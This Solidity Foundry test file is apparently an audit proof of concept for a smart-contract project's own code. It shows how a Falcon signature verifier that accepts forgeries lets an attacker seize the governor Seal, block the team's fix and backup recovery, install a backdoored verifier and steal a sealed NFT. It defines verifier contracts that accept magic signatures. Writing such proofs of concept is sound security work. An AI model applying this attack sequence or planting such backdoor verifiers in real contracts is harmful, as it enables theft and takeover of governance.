// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// PoC: live-verifier-forgery-captures-governance
//
// If the launch Falcon adapter accepts forgeries (simulated by BuggyFalcon, which still passes the
// registry's known-answer test), the governor Seal is forgeable like any other Seal. The attacker
// cancels the team's fix, rotates the governor's key, cancels the team's SLH-DSA backup recovery,
// queues a backdoored SLH-DSA verifier, and steals a sealed Boy. After 30 days the buggy Falcon
// verifier is still live and the attacker's SLH-DSA verifier activates.
//
// Run from contracts/ after copying into test/poc/:
//     forge test --match-path test/poc/live-verifier-forgery-captures-governance.t.sol -vv

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {SealFactory} from "../../src/seal/SealFactory.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {QuantumBoys} from "../../src/QuantumBoys.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";
import {MockPQVerifier} from "../mocks/MockPQVerifier.sol";

/// Stands in for the launch Falcon adapter with a latent forgery bug (e.g. a missing norm check):
/// it accepts every genuine signature, so it passes the registry's known-answer test, but it also
/// accepts one crafted "signature" for ANY key and message.
contract BuggyFalcon is IPQVerifier {
    MockPQVerifier public immutable inner;

    constructor(MockPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata pk, bytes calldata m, bytes calldata sig) external view returns (bool) {
        if (keccak256(sig) == keccak256(hex"bb0000")) return true; // the bug
        return inner.verify(pk, m, sig);
    }
}

/// A verifier the attacker controls: passes a known-answer test and accepts the attacker's magic sig.
contract BackdoorVerifier is IPQVerifier {
    MockPQVerifier public immutable inner;

    constructor(MockPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata pk, bytes calldata m, bytes calldata sig) external view returns (bool) {
        if (keccak256(sig) == keccak256(hex"cc0000")) return true;
        return inner.verify(pk, m, sig);
    }
}

contract LiveVerifierForgeryCapturesGovernancePoC is Base {
    bytes constant FORGED = hex"bb0000";

    BuggyFalcon buggy;
    Seal council; // the governor, a Seal as the README and tests intend
    bytes councilPk = bytes("council falcon");
    bytes councilBackupPk = bytes("council slh-dsa backup");
    bytes attackerPk = bytes("attacker falcon key");
    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        // Re-deploy the stack with the buggy launch verifier. `falcon` (the honest mock) is kept
        // only so the Base helpers can make genuine signatures.
        buggy = new BuggyFalcon(falcon);
        uint8[] memory algs = new uint8[](2);
        algs[0] = FALCON;
        algs[1] = SLH;
        address[] memory vs = new address[](2);
        vs[0] = address(buggy);
        vs[1] = address(slh);
        VerifierRegistry.KnownAnswer[] memory kats = new VerifierRegistry.KnownAnswer[](2);
        kats[0] = _kat(falcon);
        kats[1] = _kat(slh);
        registry = new VerifierRegistry(algs, vs, kats); // the buggy verifier passes the KAT
        factory = new SealFactory(registry);
        boys = new QuantumBoys(factory, address(canary), renderer, treasury, mintStart);

        council = _sealFor(councilPk, councilBackupPk);
        registry.setGovernor(address(council));
    }

    function _forge(Seal s, bytes memory pk, Seal.Call[] memory calls) internal {
        vm.prank(attacker);
        s.execute(calls, type(uint256).max, 0, pk, FORGED);
    }

    function test_liveVerifierBug_attackerCapturesGovernorAndBlocksFix() public {
        // A holder seals a Boy.
        Seal aliceSeal = _aliceSeal();
        _mint(address(aliceSeal), 1);
        assertTrue(boys.isSealed(1));

        // The bug becomes known. The team (honest governor) proposes a fixed verifier.
        MockPQVerifier fixedVerifier = new MockPQVerifier("falcon");
        VerifierRegistry.KnownAnswer memory none;
        _exec(
            council,
            councilPk,
            _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, address(fixedVerifier), none))),
            0
        );
        (address next,) = registry.pending(FALCON);
        assertEq(next, address(fixedVerifier));

        // The attacker forges the governor Seal: cancel the fix and take the governor's key.
        Seal.Call[] memory calls = new Seal.Call[](2);
        calls[0] = Seal.Call(address(registry), 0, abi.encodeCall(VerifierRegistry.cancel, (FALCON)));
        calls[1] = Seal.Call(address(council), 0, abi.encodeCall(Seal.rotateKey, (attackerPk, FORGED)));
        _forge(council, councilPk, calls);
        assertEq(council.keyHash(), keccak256(attackerPk), "governor key now the attacker's");

        // The team is locked out of the governor.
        {
            Seal.Call[] memory again = _call(
                address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, address(fixedVerifier), none))
            );
            uint256 deadline = vm.getBlockTimestamp() + 1 hours;
            bytes memory sig = _signExec(council, councilPk, again, deadline, 0);
            vm.expectRevert(Seal.WrongKey.selector);
            council.execute(again, deadline, 0, councilPk, sig);
        }

        // The team's backup key (SLH-DSA, a different scheme) starts a recovery; the attacker cancels it
        // with another forged Falcon execute, and replaces the backup so it can never be used again.
        {
            bytes32 newKeyHash = keccak256("team new falcon");
            bytes memory slhSig = slh.sign(councilBackupPk, abi.encodePacked(council.recoveryDigest(newKeyHash, 0)));
            council.startRecovery(newKeyHash, councilBackupPk, slhSig);
            assertEq(council.pendingKeyHash(), newKeyHash);

            Seal.Call[] memory c2 = new Seal.Call[](2);
            c2[0] = Seal.Call(address(council), 0, abi.encodeCall(Seal.cancelRecovery, ()));
            c2[1] = Seal.Call(address(council), 0, abi.encodeCall(Seal.setBackup, (SLH, keccak256("attacker backup"))));
            _forge(council, attackerPk, c2);
            assertEq(council.pendingKeyHash(), bytes32(0), "team recovery cancelled");
            assertEq(council.backupKeyHash(), keccak256("attacker backup"), "team backup replaced");
        }

        // The attacker now owns governance and can even queue a backdoored SLH-DSA verifier
        // (it passes the stored known-answer test), so backups will be breakable too.
        BackdoorVerifier backdoor = new BackdoorVerifier(slh);
        _forge(
            council,
            attackerPk,
            _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (SLH, address(backdoor), none)))
        );

        // Meanwhile any sealed Boy moves without its owner's signature.
        _forge(aliceSeal, alicePk, _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(aliceSeal), attacker, 1))));
        assertEq(boys.ownerOf(1), attacker, "sealed Boy stolen");

        // 30 days later the fix never arrives; the buggy verifier stays, and the backdoor goes live.
        vm.warp(vm.getBlockTimestamp() + 30 days);
        vm.expectRevert(VerifierRegistry.NothingPending.selector);
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), address(buggy), "buggy verifier is permanent");
        registry.activate(SLH);
        assertEq(registry.verifierOf(SLH), address(backdoor), "attacker's SLH verifier live");
    }
}
